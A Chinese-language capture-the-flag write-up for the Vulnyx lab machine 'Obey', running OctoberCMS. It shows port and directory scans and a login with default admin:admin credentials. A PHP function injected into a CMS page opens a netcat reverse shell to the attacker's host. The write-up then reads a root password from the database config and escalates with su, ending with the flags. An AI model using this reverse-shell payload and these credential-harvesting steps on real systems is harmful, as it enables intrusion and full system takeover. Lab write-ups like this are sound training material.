---
date: 2025-05-07T22:22:20+08:00
title : 'Vulnyx-Obey'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sP 192.168.31.1/24 --min-rate 10000 | grep -B 2 'PCS'
Nmap scan report for ober.nyx (192.168.31.81)
Host is up (0.00012s latency).
MAC Address: 08:00:27:80:2C:59 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
```

把 ober.nyx 加入 hosts

```text
$ nmap -p- 192.168.31.81 --min-rate 5000
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-07 10:29 EDT
Nmap scan report for ober.nyx (192.168.31.81)
Host is up (0.00016s latency).
Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
8080/tcp open  http-proxy
MAC Address: 08:00:27:80:2C:59 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 2.93 seconds

$ nmap -sVC -O 192.168.31.81 -p 22,80,8080 -oN nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-07 10:29 EDT
Nmap scan report for ober.nyx (192.168.31.81)
Host is up (0.00056s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 27:21:9e:b5:39:63:e9:1f:2c:b2:6b:d3:3a:5f:31:7b (RSA)
|   256 bf:90:8a:a5:d7:e5:de:89:e6:1a:36:a1:93:40:18:57 (ECDSA)
|_  256 95:1f:32:95:78:08:50:45:cd:8c:7c:71:4a:d4:6c:1c (ED25519)
80/tcp   open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: Homepage &#124; My new websites
|_http-server-header: Apache/2.4.38 (Debian)
8080/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-server-header: Apache/2.4.38 (Debian)
|_http-open-proxy: Proxy might be redirecting requests
|_http-title: Site doesn't have a title (text/html).
MAC Address: 08:00:27:80:2C:59 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.26 seconds

$ feroxbuster -u 'http://ober.nyx' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt --random-agent -x php,html,txt,zip
404      GET       14l       33w      440c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        9l       28w      273c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET        5l      150w     6379c http://ober.nyx/themes/vojtasvoboda-newage/assets/css/new-age.min.css
200      GET      778l     1216w    12958c http://ober.nyx/themes/vojtasvoboda-newage/assets/vendor/simple-line-icons/css/simple-line-icons.css
200      GET      224l      625w     9843c http://ober.nyx/index.php
301      GET        9l       28w      305c http://ober.nyx/themes => http://ober.nyx/themes/
301      GET        9l       28w      306c http://ober.nyx/modules => http://ober.nyx/modules/
200      GET        7l      662w    58072c http://ober.nyx/themes/vojtasvoboda-newage/assets/vendor/bootstrap/js/bootstrap.min.js
200      GET        7l       26w      905c http://ober.nyx/themes/vojtasvoboda-newage/assets/js/new-age.min.js
200      GET      224l      625w     9843c http://ober.nyx/0
200      GET        2l     1276w    88145c http://ober.nyx/themes/vojtasvoboda-newage/assets/vendor/jquery/jquery.min.js
200      GET        7l     1966w   155758c http://ober.nyx/themes/vojtasvoboda-newage/assets/vendor/bootstrap/css/bootstrap.min.css
200      GET      794l     4527w   326822c http://ober.nyx/themes/vojtasvoboda-newage/assets/img/demo-screen-1.jpg
200      GET        1l        2w    17157c http://ober.nyx/themes/vojtasvoboda-newage/assets/device-mockups/device-mockups.min.css
200      GET        1l       44w     2532c http://ober.nyx/themes/vojtasvoboda-newage/assets/vendor/jquery-easing/jquery.easing.min.js
200      GET        5l       83w    56517c http://ober.nyx/themes/vojtasvoboda-newage/assets/vendor/fontawesome-free/css/all.min.css
200      GET      106l      274w     7068c http://ober.nyx/themes/vojtasvoboda-newage/assets/img/google-play-badge.svg
200      GET      129l      225w    12224c http://ober.nyx/themes/vojtasvoboda-newage/assets/img/app-store-badge.svg
200      GET      224l      625w     9843c http://ober.nyx/
301      GET        9l       28w      306c http://ober.nyx/storage => http://ober.nyx/storage/
301      GET        9l       28w      306c http://ober.nyx/plugins => http://ober.nyx/plugins/
301      GET        9l       28w      310c http://ober.nyx/themes/demo => http://ober.nyx/themes/demo/
302      GET       12l       22w      418c http://ober.nyx/backend/backend/auth => http://ober.nyx/backend/backend/auth/signin
302      GET       12l       22w      390c http://ober.nyx/backend => http://ober.nyx/backend/backend/auth
301      GET        9l       28w      313c http://ober.nyx/modules/system => http://ober.nyx/modules/system/
301      GET        9l       28w      318c http://ober.nyx/themes/demo/content => http://ober.nyx/themes/demo/content/
301      GET        9l       28w      317c http://ober.nyx/themes/demo/assets => http://ober.nyx/themes/demo/assets/
301      GET        9l       28w      305c http://ober.nyx/vendor => http://ober.nyx/vendor/
301      GET        9l       28w      320c http://ober.nyx/modules/system/assets => http://ober.nyx/modules/system/assets/
301      GET        9l       28w      310c http://ober.nyx/storage/cms => http://ober.nyx/storage/cms/

$ feroxbuster -u 'http://ober.nyx:8080' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt --random-agent -x php,html,txt,zip
404      GET        9l       31w      272c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        9l       28w      275c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET        7l       28w      186c http://ober.nyx:8080/
200      GET        7l       28w      186c http://ober.nyx:8080/index.html
```

用 admin:admin 成功登录

看到很多渲染标签之类的东西，我们尝试  SSTI

有 SSTI 的漏洞，去 payloadallthethings 找一些可用的payload即可

这里我用另一个漏洞

可以在 default.htm 的 code 部分以 function 的方式去写入 php 代码

```text
function OnInit(){
    system('busybox nc 192.168.31.187 1234 -e /bin/bash');
}
```

重新加载首页即可获得 shell

```text
(remote) www-data@ober:/var/www/html/octobercms$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

(remote) www-data@ober:/var/www/html/octobercms/config$ cat database.php | grep mysql -C 10
    |--------------------------------------------------------------------------
    | Default Database Connection Name
    |--------------------------------------------------------------------------
    |
    | Here you may specify which of the database connections below you wish
    | to use as your default connection for all database work. Of course
    | you may use many connections at once using the Database library.
    |
    */

    'default' => 'mysql',

    /*
    |--------------------------------------------------------------------------
    | Database Connections
    |--------------------------------------------------------------------------
    |
    | Here are each of the database connections setup for your application.
    | Of course, examples of configuring each database platform that is
    | supported by Laravel is shown below to make development simple.
    |
--
    */

    'connections' => [

        'sqlite' => [
            'driver'   => 'sqlite',
            'database' => 'storage/database.sqlite',
            'prefix'   => '',
        ],

        'mysql' => [
            'driver'     => 'mysql',
            'engine'     => 'InnoDB',
            'host'       => 'localhost',
            'port'       => '3306',
            'database'   => 'octoberdb',
            'username'   => 'root',
            'password'   => 'root',
         // 'password'   => 'r00tP@ssW0rd',
            'charset'    => 'utf8mb4',
            'collation'  => 'utf8mb4_unicode_ci',
            'prefix'     => '',

(remote) www-data@ober:/var/www/html/octobercms/config$ su
Password: r00tP@ssW0rd
root@ober:/var/www/html/octobercms/config# id
uid=0(root) gid=0(root) groups=0(root)

root@ober:~# cat /home/c0w/user.txt && cat /root/root.txt
75970994f3256f77ad3ffca0ee61e3cc
5dfcd9cc7d148d769538039077e5d021
```
